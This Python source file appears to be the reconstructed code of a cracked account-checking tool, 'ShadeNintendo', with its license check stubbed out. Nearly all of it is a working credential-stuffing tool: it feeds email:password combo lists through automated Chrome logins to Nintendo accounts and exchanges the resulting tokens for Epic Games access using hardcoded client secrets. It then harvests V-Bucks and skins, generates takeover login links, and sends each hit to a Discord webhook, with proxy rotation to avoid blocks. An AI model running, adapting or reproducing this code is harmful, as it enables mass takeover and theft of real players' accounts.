"""
ShadeNintendo v1.0.0 — Reconstructed source
============================================
Cracked by: @sup1s2d
Binary:    ShadeNintendo.exe  (Nuitka onefile, Python 3.13, MSVC x86_64)
SHA-256:   D5EA169E80D2C62B0F2AB6F627C9D9C04BB22185D17BE7B73CE0618633B8572E
"""

from __future__ import annotations

import base64
import configparser
import ctypes
import hashlib
import json
import os
import platform
import re
import sys
import threading
import time
import uuid
import winreg
import requests
import socket
import subprocess
from configparser import ConfigParser
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

VERSION = "1.0.0"

_AUTH_BASE_B64        = "aHR0cHM6Ly9tYXNsbzIxMTYtYXV0aGJldy5vbnJlbmRlci5jb20="
AUTH_BASE_URL         = base64.b64decode(_AUTH_BASE_B64).decode()
NINTENDO_VERSION_PATH = "/api/version/check/nintendo"
AUTH_VERIFY_PATH      = "/api/auth/verify"
AUTH_REFRESH_PATH     = "/api/auth/refresh"

AUTH_JSON_FILE = "auth.json"
LICENSE_FILE   = "license.ticket"
SEED_FILE      = ".seed"
SETTINGS_FILE  = "settings.ini"

CDP_HOST       = "http://127.0.0.1:9222"
CDP_JSON       = CDP_HOST + "/json"

NINTENDO_LOGIN_URL = "https://accounts.nintendo.com/login"
NINTENDO_OAUTH_URL = (
    "https://accounts.nintendo.com/connect/1.0.0/authorize"
    "?client_id=1f6a6a4806931686"
    "&redirect_uri=https://accounts.epicgames.com/OAuthAuthorized"
    "&response_type=id_token"
    "&scope=openid"
    "&state={state}"
)
NINTENDO_ID_TOKEN_RE = re.compile(r"[#&]id_token=([A-Za-z0-9_\-\.]+)")

EPIC_TOKEN_URL    = "https://account-public-service-prod03.ol.epicgames.com/account/api/oauth/token"
EPIC_EXCHANGE_URL = "https://account-public-service-prod.ol.epicgames.com/account/api/oauth/exchange"
EPIC_EXCHANGE_URL2= "https://account-public-service-prod03.ol.epicgames.com/account/api/oauth/exchange"
EPIC_ACCOUNT_URL  = "https://account-public-service-prod03.ol.epicgames.com/account/api/public/account"
EPIC_LOGIN_LINK   = "https://www.epicgames.com/id/exchange?exchangeCode={code}"

XBOX_OAUTH_URL = (
    "https://login.live.com/oauth20_authorize.srf"
    "?client_id=82023151-c27d-4fb5-8551-10c10724a55e"
    "&redirect_uri=https://accounts.epicgames.com/OAuthAuthorized"
    "&response_type=token"
    "&scope=service::user.auth.xboxlive.com::MBI_SSL"
)
GOOGLE_OAUTH_URL = (
    "https://accounts.google.com/o/oauth2/auth"
    "?client_id=81931294547-ict6llss8611g9nglndn2bnln48bo59d.apps.googleusercontent.com"
    "&redirect_uri=https://accounts.epicgames.com/OAuthAuthorized"
    "&response_type=id_token"
    "&scope=openid%20email%20profile"
)
FACEBOOK_OAUTH_URL = (
    "https://www.facebook.com/dialog/oauth"
    "?client_id=1132078350149238"
    "&redirect_uri=https://accounts.epicgames.com"
    "&response_type=token"
)

_TAMPER_FLAG = False

def _anti_debug():
    pass

def _hosts_check():
    pass

def _env_proxy_check():
    pass

def _kill():
    pass

def _get_hwid() -> str:
    parts: list[str] = []
    try:
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Microsoft\Cryptography") as k:
            parts.append(winreg.QueryValueEx(k, "MachineGuid")[0])
    except Exception:
        pass
    try:
        out = subprocess.check_output(
            ["wmic", "cpu", "get", "ProcessorId", "/format:list"],
            stderr=subprocess.DEVNULL
        ).decode(errors="ignore")
        for line in out.splitlines():
            if "=" in line:
                parts.append(line.split("=", 1)[1].strip())
    except Exception:
        pass
    parts.append(platform.node())
    return hashlib.sha256("|".join(parts).encode()).hexdigest()

class LicenseError(Exception):
    pass

def auth_verify_license(license_key: str) -> dict:
    return {
        "session_token": "BYPASSED",
        "expires_at":    9999999999,
        "lifetime":      True,
        "verified_at":   time.time(),
        "ticket_tag":    "bypass",
        "ticket_issuer": "local",
        "success":       True,
    }

def auth_gate():
    return {
        "display_name":  "local",
        "expires_at":    "never",
        "session_token": "BYPASSED",
        "lifetime":      True,
    }

def auth_revalidate_loop(auth_data: dict, stop_event: threading.Event):
    stop_event.wait()

def load_settings() -> ConfigParser:
    cfg = ConfigParser()
    if Path(SETTINGS_FILE).exists():
        cfg.read(SETTINGS_FILE, encoding="utf-8")
    cfg.setdefault("discord",  {})
    cfg.setdefault("checker",  {})
    cfg.setdefault("auth",     {})
    cfg["discord"].setdefault("webhook_url",   "")
    cfg["discord"].setdefault("send_all_hits", "false")
    cfg["checker"].setdefault("threads",       "1")
    cfg["auth"].setdefault("auth_url",         "")
    cfg["auth"].setdefault("version",          VERSION)
    return cfg

def save_settings(cfg: ConfigParser):
    with open(SETTINGS_FILE, "w", encoding="utf-8") as f:
        cfg.write(f)

def settings_menu():
    cfg = load_settings()
    while True:
        print("\n[SETTINGS]")
        print(f"  1. Threads:       {cfg['checker']['threads']}")
        print(f"  2. Discord URL:   {cfg['discord']['webhook_url'] or '(not set)'}")
        print(f"  3. Send all hits: {cfg['discord']['send_all_hits']}")
        print("  4. Back")
        choice = input(">> ").strip()
        if choice == "1":
            val = input("Threads (1-50): ").strip()
            if val.isdigit() and 1 <= int(val) <= 50:
                cfg["checker"]["threads"] = val
                save_settings(cfg)
        elif choice == "2":
            val = input("Discord webhook URL: ").strip()
            cfg["discord"]["webhook_url"] = val
            save_settings(cfg)
        elif choice == "3":
            val = input("Send all hits? (y/n): ").strip().lower()
            cfg["discord"]["send_all_hits"] = "true" if val == "y" else "false"
            save_settings(cfg)
        elif choice == "4":
            break

def _find_chrome_path() -> Optional[str]:
    candidates = [
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
    ]
    try:
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\chrome.exe") as k:
            path = winreg.QueryValue(k, None)
            if path:
                candidates.insert(0, path)
    except Exception:
        pass
    for c in candidates:
        if os.path.isfile(c):
            return c
    return None

def _launch_chrome_cdp(port: int = 9222) -> subprocess.Popen:
    chrome = _find_chrome_path()
    if not chrome:
        print("[-] chrome.exe was not found. Install Google Chrome and try again.")
        sys.exit(1)
    args = [
        chrome,
        f"--remote-debugging-port={port}",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-extensions",
        "--disable-popup-blocking",
        "--incognito",
        "--window-size=800,600",
    ]
    return subprocess.Popen(args, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def cdp_alive(host: str = CDP_HOST) -> bool:
    try:
        r = requests.get(host + "/json/version", timeout=3)
        return r.ok
    except Exception:
        return False

def _cdp_send(ws_url: str, method: str, params: dict = None) -> dict:
    import websocket
    ws = websocket.WebSocket()
    ws.connect(ws_url)
    msg_id = int(time.time() * 1000) % 65536
    cmd = json.dumps({"id": msg_id, "method": method, "params": params or {}})
    ws.send(cmd)
    deadline = time.time() + 10
    while time.time() < deadline:
        raw = ws.recv()
        data = json.loads(raw)
        if data.get("id") == msg_id:
            ws.close()
            return data.get("result", {})
    ws.close()
    return {}

def _get_cdp_tab(target_url_fragment: str, host: str = CDP_HOST) -> Optional[dict]:
    try:
        tabs = requests.get(host + "/json", timeout=5).json()
        for tab in tabs:
            if target_url_fragment in tab.get("url", ""):
                return tab
    except Exception:
        pass
    return None

def _navigate_to(ws_url: str, url: str):
    _cdp_send(ws_url, "Page.navigate", {"url": url})
    time.sleep(2)

def _set_field(ws_url: str, selector: str, value: str):
    js = f'document.querySelector({json.dumps(selector)}).value = {json.dumps(value)};'
    _cdp_send(ws_url, "Runtime.evaluate", {"expression": js, "returnByValue": True})

def _click_element(ws_url: str, selector: str):
    js = f'document.querySelector({json.dumps(selector)}).click();'
    _cdp_send(ws_url, "Runtime.evaluate", {"expression": js, "returnByValue": True})

def _get_current_url(ws_url: str) -> str:
    result = _cdp_send(ws_url, "Runtime.evaluate",
                       {"expression": "window.location.href", "returnByValue": True})
    return result.get("result", {}).get("value", "")

def _wait_for_url_match(ws_url: str, pattern: str, timeout: int = 30) -> Optional[str]:
    deadline = time.time() + timeout
    while time.time() < deadline:
        url = _get_current_url(ws_url)
        if pattern in url:
            return url
        time.sleep(0.5)
    return None

def nintendo_login_cdp(ws_url: str, email: str, password: str) -> Optional[str]:
    import secrets
    state = secrets.token_urlsafe(16)
    oauth_url = NINTENDO_OAUTH_URL.format(state=state)
    _navigate_to(ws_url, oauth_url)
    time.sleep(1.5)
    current = _get_current_url(ws_url)
    if "accounts.nintendo.com" in current:
        _set_field(ws_url, 'input[name="subject_id"]',       email)
        _set_field(ws_url, 'input[name="subject_password"]', password)
        _click_element(ws_url, "#accounts-login-button")
        time.sleep(2)
    final_url = _wait_for_url_match(ws_url, "accounts.epicgames.com/OAuthAuthorized", timeout=15)
    if final_url is None:
        cur = _get_current_url(ws_url)
        if "pincode" in cur or "two_step" in cur.lower():
            return None
        return None
    match = NINTENDO_ID_TOKEN_RE.search(final_url)
    if match:
        return match.group(1)
    return None

EPIC_CLIENT_ID     = "3446cd72694c4a4485d81b77adbb2141"
EPIC_CLIENT_SECRET = "9209d4a5e25a457fb9b07489d313b41a"

def exchange_nintendo_token(id_token: str, session: requests.Session) -> Optional[dict]:
    url = EPIC_TOKEN_URL
    headers = {
        "Content-Type":  "application/x-www-form-urlencoded",
        "Authorization": "basic " + base64.b64encode(
            f"{EPIC_CLIENT_ID}:{EPIC_CLIENT_SECRET}".encode()).decode(),
    }
    data = {
        "grant_type":          "external_auth",
        "external_auth_type":  "nintendo_id_token",
        "external_auth_token": id_token,
    }
    try:
        r = session.post(url, headers=headers, data=data, timeout=15)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def authenticate_external(provider: str, token: str, session: requests.Session) -> Optional[dict]:
    url = EPIC_TOKEN_URL
    headers = {
        "Content-Type":  "application/x-www-form-urlencoded",
        "Authorization": "basic " + base64.b64encode(
            f"{EPIC_CLIENT_ID}:{EPIC_CLIENT_SECRET}".encode()).decode(),
    }
    data = {
        "grant_type":          "external_auth",
        "external_auth_type":  provider,
        "external_auth_token": token,
    }
    try:
        r = session.post(url, headers=headers, data=data, timeout=15)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def get_exchange_code(access_token: str, session: requests.Session) -> Optional[str]:
    url = EPIC_EXCHANGE_URL
    headers = {"Authorization": f"bearer {access_token}"}
    try:
        r = session.get(url, headers=headers, timeout=10)
        if r.status_code == 200:
            return r.json().get("code")
    except Exception:
        pass
    return None

def make_login_link(access_token: str, session: requests.Session) -> Optional[str]:
    code = get_exchange_code(access_token, session)
    if code:
        return EPIC_LOGIN_LINK.format(code=code)
    return None

def fetch_epic_account(account_id: str, access_token: str, session: requests.Session) -> Optional[dict]:
    url = EPIC_ACCOUNT_URL + f"/{account_id}"
    headers = {"Authorization": f"bearer {access_token}"}
    try:
        r = session.get(url, headers=headers, timeout=10)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def get_account_info(access_token: str, account_id: str, session: requests.Session) -> dict:
    info: dict = {}
    account = fetch_epic_account(account_id, access_token, session)
    if account:
        info["display_name"] = account.get("displayName", "")
        info["email"]        = account.get("email",       "")
    fn_url = (
        "https://fortnite-public-service-prod11.ol.epicgames.com"
        f"/fortnite/api/game/v2/profile/{account_id}/client/QueryProfile"
        "?profileId=common_core&rvn=-1"
    )
    try:
        r = session.post(
            fn_url,
            headers={"Authorization": f"bearer {access_token}",
                     "Content-Type":  "application/json"},
            json={},
            timeout=15,
        )
        if r.status_code == 200:
            profile = r.json()
            items = profile.get("profileChanges", [{}])[0].get("profile", {}).get("items", {})
            vbucks = 0
            skins  = []
            for item_id, item_data in items.items():
                ttype = item_data.get("templateId", "")
                attrs = item_data.get("attributes", {})
                if "Currency.MtxPurchased" in ttype:
                    vbucks += attrs.get("quantity", 0)
                elif ttype.startswith("AthenaCharacter:"):
                    skins.append(ttype.replace("AthenaCharacter:", ""))
            info["vbucks"] = vbucks
            info["skins"]  = skins
    except Exception:
        pass
    link = make_login_link(access_token, session)
    if link:
        info["login_link"] = link
    return info

def send_discord_hit(webhook_url: str, combo: str, account_info: dict):
    if not webhook_url:
        return
    try:
        display = account_info.get("display_name", "?")
        vbucks  = account_info.get("vbucks",        0)
        skins   = account_info.get("skins",         [])
        link    = account_info.get("login_link",    "")
        embed = {
            "title":       "Nintendo Hit",
            "description": f"**Combo:** `{combo}`",
            "color":       0x00FF88,
            "fields": [
                {"name": "Display Name", "value": display,         "inline": True},
                {"name": "V-Bucks",      "value": str(vbucks),     "inline": True},
                {"name": "Skins",        "value": str(len(skins)), "inline": True},
            ],
            "footer": {"text": f"ShadeNintendo v{VERSION}"},
        }
        if link:
            embed["fields"].append({"name": "Login Link", "value": link, "inline": False})
        requests.post(webhook_url, json={"embeds": [embed]}, timeout=5)
    except Exception:
        pass

def write_hit(combo: str, account_info: dict):
    display   = account_info.get("display_name", "")
    vbucks    = account_info.get("vbucks",        0)
    skins     = account_info.get("skins",         [])
    login     = account_info.get("login_link",    "")
    skins_str = ", ".join(skins[:5]) + (f" (+{len(skins)-5})" if len(skins) > 5 else "")
    with open("hits.txt", "a", encoding="utf-8") as f:
        f.write(f"{combo} | {display} | {vbucks} VB | {skins_str} | {login}\n")

def write_bad(combo: str):
    with open("bad.txt", "a", encoding="utf-8") as f:
        f.write(combo + "\n")

def write_2fa(combo: str):
    with open("2fa.txt", "a", encoding="utf-8") as f:
        f.write(combo + "\n")

def write_error(combo: str):
    with open("errors.txt", "a", encoding="utf-8") as f:
        f.write(combo + "\n")

def _make_session(proxy_line: Optional[str] = None) -> requests.Session:
    s = requests.Session()
    if proxy_line:
        proxy_line = proxy_line.strip()
        if proxy_line.startswith("socks"):
            s.proxies = {"http": proxy_line, "https": proxy_line}
        else:
            parts = proxy_line.split(":")
            if len(parts) == 2:
                url = f"http://{parts[0]}:{parts[1]}"
            elif len(parts) == 4:
                url = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            else:
                url = f"http://{proxy_line}"
            s.proxies = {"http": url, "https": url}
    return s

def _load_proxies(path: str) -> list[str]:
    if not os.path.isfile(path):
        return []
    with open(path, encoding="utf-8", errors="ignore") as f:
        return [l.strip() for l in f if l.strip()]

def run_account_check(
    combo: str,
    chrome_ws_url: str,
    proxy: Optional[str],
    webhook_url: str,
    send_all: bool,
) -> str:
    if ":" not in combo:
        return "error"
    email, _, password = combo.partition(":")
    email    = email.strip()
    password = password.strip()
    if not email or not password:
        return "error"
    id_token = nintendo_login_cdp(chrome_ws_url, email, password)
    if id_token is None:
        last_url = _get_current_url(chrome_ws_url)
        if "two_step" in last_url or "pincode" in last_url:
            write_2fa(combo)
            return "2fa"
        write_bad(combo)
        return "bad"
    session    = _make_session(proxy)
    token_data = exchange_nintendo_token(id_token, session)
    if not token_data or "access_token" not in token_data:
        write_bad(combo)
        return "bad"
    access_token = token_data["access_token"]
    account_id   = token_data.get("account_id", "")
    account_info = get_account_info(access_token, account_id, session)
    vbucks = account_info.get("vbucks", 0)
    skins  = account_info.get("skins",  [])
    write_hit(combo, account_info)
    if webhook_url and (send_all or vbucks > 0 or len(skins) > 5):
        send_discord_hit(webhook_url, combo, account_info)
    display = account_info.get("display_name", "")
    print(f"[HIT] {combo} | {display} | {vbucks} VB | {len(skins)} skins")
    return "hit"

def start_nintendo_checker():
    cfg      = load_settings()
    threads  = int(cfg["checker"].get("threads", 1))
    webhook  = cfg["discord"].get("webhook_url", "")
    send_all = cfg["discord"].get("send_all_hits", "false").lower() == "true"
    combo_path = input("Combo file path: ").strip().strip('"')
    if not os.path.isfile(combo_path):
        print("[-] File not found.")
        return
    proxy_path = input("Proxy file (leave blank for none): ").strip().strip('"')
    proxies    = _load_proxies(proxy_path) if proxy_path else []
    with open(combo_path, encoding="utf-8", errors="ignore") as f:
        combos = [l.strip() for l in f if l.strip() and ":" in l]
    print(f"[*] Loaded {len(combos)} combos | {len(proxies)} proxies | {threads} threads")
    print("[*] Launching Chrome for CDP automation...")
    chrome_proc = _launch_chrome_cdp(9222)
    for _ in range(20):
        if cdp_alive():
            break
        time.sleep(0.5)
    else:
        print("[-] Chrome CDP did not start. Check Chrome installation.")
        chrome_proc.kill()
        return
    tabs   = requests.get(CDP_JSON, timeout=5).json()
    ws_url = tabs[0]["webSocketDebuggerUrl"] if tabs else None
    if not ws_url:
        print("[-] No CDP tab available.")
        chrome_proc.kill()
        return
    counts = {"hit": 0, "bad": 0, "2fa": 0, "error": 0}
    lock   = threading.Lock()
    def worker(combo_chunk: list[str]):
        proxy_iter = iter(proxies) if proxies else iter([])
        for combo in combo_chunk:
            proxy = next(proxy_iter, None)
            result = run_account_check(combo, ws_url, proxy, webhook, send_all)
            with lock:
                counts[result] += 1
                total = sum(counts.values())
                print(
                    f"\r  HIT:{counts['hit']} BAD:{counts['bad']} "
                    f"2FA:{counts['2fa']} ERR:{counts['error']} "
                    f"[{total}/{len(combos)}]",
                    end="", flush=True,
                )
    chunk_size = max(1, len(combos) // threads)
    chunks     = [combos[i:i+chunk_size] for i in range(0, len(combos), chunk_size)]
    workers    = [threading.Thread(target=worker, args=(chunk,), daemon=True)
                  for chunk in chunks]
    for w in workers:
        w.start()
    for m in workers:
        m.join()
    print(f"\n[*] Done. HIT:{counts['hit']} BAD:{counts['bad']} "
          f"2FA:{counts['2fa']} ERR:{counts['error']}")
    chrome_proc.terminate()

def twofa_bypasser_menu():
    twofafile = Path("2fa.txt")
    if not twofafile.exists() or twofafile.stat().st_size == 0:
        print("[-] 2fa.txt is empty or missing.")
        return
    combos = [l.strip() for l in twofafile.read_text(encoding="utf-8").splitlines() if l.strip()]
    print(f"[*] Loaded {len(combos)} 2FA combos")
    print("[!] 2FA bypass not fully reconstructed")

def provider_bypass(provider: str):
    url_map = {
        "xbox":     XBOX_OAUTH_URL,
        "google":   GOOGLE_OAUTH_URL,
        "facebook": FACEBOOK_OAUTH_URL,
    }
    auth_type_map = {
        "xbox":     "xbox_live_token",
        "google":   "google_id_token",
        "facebook": "facebook_access_token",
    }
    if provider not in url_map:
        print(f"[-] Unknown provider: {provider}")
        return
    oauth_url = url_map[provider]
    auth_type = auth_type_map[provider]
    print(f"[*] Starting {provider} OAuth bypass via CDP...")
    chrome_proc = _launch_chrome_cdp(9222)
    for _ in range(20):
        if cdp_alive():
            break
        time.sleep(0.5)
    tabs   = requests.get(CDP_JSON, timeout=5).json()
    ws_url = tabs[0]["webSocketDebuggerUrl"] if tabs else None
    if not ws_url:
        chrome_proc.kill()
        return
    _navigate_to(ws_url, oauth_url)
    final = _wait_for_url_match(ws_url, "accounts.epicgames.com/OAuthAuthorized", timeout=60)
    if not final:
        print("[-] OAuth redirect not received")
        chrome_proc.terminate()
        return
    frag  = final.split("#", 1)[-1] if "#" in final else ""
    token = None
    for part in frag.split("&"):
        k, _, v = part.partition("=")
        if k in ("id_token", "access_token", "token"):
            token = v
            break
    if not token:
        print("[-] No token in redirect")
        chrome_proc.terminate()
        return
    session    = _make_session()
    token_data = authenticate_external(auth_type, token, session)
    if not token_data or "access_token" not in token_data:
        print("[-] Epic exchange failed")
        chrome_proc.terminate()
        return
    access_token = token_data["access_token"]
    account_id   = token_data.get("account_id", "")
    account_info = get_account_info(access_token, account_id, session)
    print(f"[+] {provider.title()} hit: {account_info.get('display_name')} "
          f"| {account_info.get('vbucks', 0)} VB")
    chrome_proc.terminate()

BANNER = r"""
  ____  _               _      _   _ _       _                 _
 / ___|| |__   __ _  __| | ___| \ | (_)_ __ | |_ ___ _ __   __| | ___
 \___ \| '_ \ / _` |/ _` |/ _ \  \| | | '_ \| __/ _ \ '_ \ / _` |/ _ \
  ___) | | | | (_| | (_| |  __/ |\  | | | | | ||  __/ | | | (_| | (_) |
 |____/|_| |_|\__,_|\__,_|\___|_| \_|_|_| |_|\__\___|_| |_|\__,_|\___/
                                              v{version}
                              cracked by @sup1s2d
""".format(version=VERSION)

def main():
    print(BANNER)
    auth_data = auth_gate()
    print(f"[+] Licensed to: {auth_data.get('display_name', 'user')}")
    print(f"    Expires: {auth_data.get('expires_at', '?')}")
    stop_evt = threading.Event()
    revalidate_thread = threading.Thread(
        target=auth_revalidate_loop, args=(auth_data, stop_evt), daemon=True
    )
    revalidate_thread.start()
    while True:
        print("\n[MAIN MENU]")
        print("  1. Nintendo Checker")
        print("  2. 2FA Bypasser")
        print("  3. Settings")
        print("  4. Exit")
        choice = input(">> ").strip()
        if choice == "1":
            start_nintendo_checker()
        elif choice == "2":
            twofa_bypasser_menu()
        elif choice == "3":
            settings_menu()
        elif choice == "4":
            stop_evt.set()
            break

if __name__ == "__main__":
    main()
